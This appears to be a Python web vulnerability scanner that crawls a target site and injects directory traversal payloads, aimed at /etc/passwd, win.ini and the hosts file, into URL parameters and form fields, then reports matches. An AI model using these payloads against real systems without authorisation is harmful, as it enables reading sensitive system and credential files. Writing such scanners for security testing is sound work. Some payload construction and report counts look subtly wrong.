import sys
import json
import os
import time
from urllib.parse import urljoin, urlparse
from crawler import SiteCrawler
import requests
from bs4 import BeautifulSoup

DIR_TRAVERSAL_PAYLOADS = [
    "../../../../../../../../../../etc/passwd",
    "../../../../../../../../../../etc/passwd%00",
    "../../../../../../../../../../windows/win.ini",
    "../../../../../../../../../../windows/win.ini%00",
    "../".join(['..'] * 20) + "etc/passwd",
    "../".join(['..'] * 20) + "windows/win.ini",
    "%2e%2e%2f" * 8 + "etc/passwd",
    "..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini", 
    "....//....//....//....//....//....//....//etc/passwd", 
    "..///////..////..//////etc/passwd", 
    "/var/www/html/",
    "C:\\Windows\\System32\\drivers\\etc\\hosts" 
]

class DirectoryTraversalScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.results = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        self.session.verify = False
        self.requests_made = 0
        self.start_time = time.time()
        self.vulnerable_endpoints = set()

    def is_vulnerable_response(self, response):
        """Check if response indicates directory traversal vulnerability"""
        content = response.text.lower()
        
        indicators = [
            'root:x:0:0:root',
            'for 16-bit app support', 
            '[extensions]', 
            '[fonts]',
            'mysql',  
            'apache',  
            'nobody:x:',  
            '/bin/bash',  
            'sensitive system file', 
            'password file'  
        ]
        
        return any(indicator in content for indicator in indicators)

    def test_parameter(self, url, param_name, original_value):
        """Test a single parameter for directory traversal"""
        base_url = url.split('?')[0]
        query_params = {}
        
        if '?' in url:
            from urllib.parse import parse_qs, urlparse
            parsed = urlparse(url)
            query_params = parse_qs(parsed.query)
        
        vulnerabilities = []
        
        for payload in DIR_TRAVERSAL_PAYLOADS:
            try:
                test_params = query_params.copy()
                test_params[param_name] = payload
                
                response = self.session.get(base_url, params=test_params, timeout=10)
                self.requests_made += 1
                
                if self.is_vulnerable_response(response):
                    vulnerability = {
                        'url': url,
                        'parameter': param_name,
                        'payload': payload,
                        'status_code': response.status_code,
                        'response_length': len(response.text),
                        'description': f"Directory Traversal vulnerability found in parameter '{param_name}'",
                        'method': 'GET'
                    }
                    vulnerabilities.append(vulnerability)
                    print(f"Directory Traversal found in {url} with parameter '{param_name}' and payload '{payload}'")
                    break
                
            except Exception as e:
                print(f"Error testing {url} with payload {payload}: {str(e)}")
        
        return vulnerabilities

    def test_form(self, form, url):
        """Test a form for directory traversal vulnerabilities"""
        vulnerabilities = []
        form_method = form.get('method', 'GET').upper()
        form_action = form.get('action', '')
        form_url = urljoin(url, form_action) if form_action else url
        
        inputs = form.find_all('input')
        input_data = {}
        
        for inp in inputs:
            name = inp.get('name')
            if name:
                input_type = inp.get('type', 'text').lower()
                value = inp.get('value', '')
                
                if input_type in ['submit', 'button', 'image', 'hidden']:
                    continue
                
                input_data[name] = value
        
        if not input_data:
            return vulnerabilities
        
        for param_name in input_data.keys():
            for payload in DIR_TRAVERSAL_PAYLOADS:
                try:
                    test_data = input_data.copy()
                    test_data[param_name] = payload
                    
                    if form_method == 'GET':
                        response = self.session.get(form_url, params=test_data, timeout=10)
                    else:
                        response = self.session.post(form_url, data=test_data, timeout=10)
                    
                    self.requests_made += 1
                    
                    if self.is_vulnerable_response(response):
                        vulnerability = {
                            'url': form_url,
                            'parameter': param_name,
                            'payload': payload,
                            'status_code': response.status_code,
                            'response_length': len(response.text),
                            'description': f"Directory Traversal vulnerability found in form field '{param_name}'",
                            'method': form_method
                        }
                        vulnerabilities.append(vulnerability)
                        print(f"Directory Traversal found in form at {form_url} with field '{param_name}' and payload '{payload}'")
                        break  
                    
                except Exception as e:
                    print(f"Error testing form at {form_url} with payload {payload}: {str(e)}")
        
        return vulnerabilities

    def scan_page(self, url):
        """Scan a single page for directory traversal vulnerabilities"""
        try:
            print(f"Scanning URL for Directory Traversal: {url}")
            response = self.session.get(url, timeout=10)
            self.requests_made += 1
            soup = BeautifulSoup(response.text, 'html.parser')
            
            if '?' in url:
                from urllib.parse import parse_qs, urlparse
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                
                for param in params.keys():
                    vulnerabilities = self.test_parameter(url, param, params[param][0])
                    self.results.extend(vulnerabilities)
            
            for form in soup.find_all('form'):
                vulnerabilities = self.test_form(form, url)
                self.results.extend(vulnerabilities)
                
        except Exception as e:
            print(f"Error scanning {url} for directory traversal: {str(e)}")

    def generate_report(self):
        """Generate a report of found vulnerabilities"""
        report_id = f"dir_traversal_{int(time.time())}"
        scan_duration = time.time() - self.start_time
        
        report_data = {
            'scan_id': report_id,
            'target_url': self.target_url,
            'timestamp': time.time(),
            'vulnerabilities': self.results,
            'scan_type': 'Directory Traversal',
            'summary': {
                'total_pages_scanned': len(self.results),
                'vulnerable_endpoints': len(self.results),
                'requests_made': self.requests_made,
                'scan_duration': round(scan_duration, 2)
            }
        }
        
        os.makedirs('reports', exist_ok=True)
        report_path = os.path.join('reports', f'{report_id}.json')
        
        with open(report_path, 'w') as f:
            json.dump(report_data, f, indent=2)
        
        print(f"REPORT_GENERATED:{report_id}")
        return report_id

def main(target_url):
    print(f"Starting Directory Traversal scan for {target_url}")
    
    crawler = SiteCrawler(target_url)
    crawler.crawl(target_url, depth=2)
    
    scanner = DirectoryTraversalScanner(target_url)
    for url in crawler.links:
        scanner.scan_page(url)
    
    report_id = scanner.generate_report()
    return report_id

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python directory_traversal.py <target_url>")
        sys.exit(1)
    main(sys.argv[1])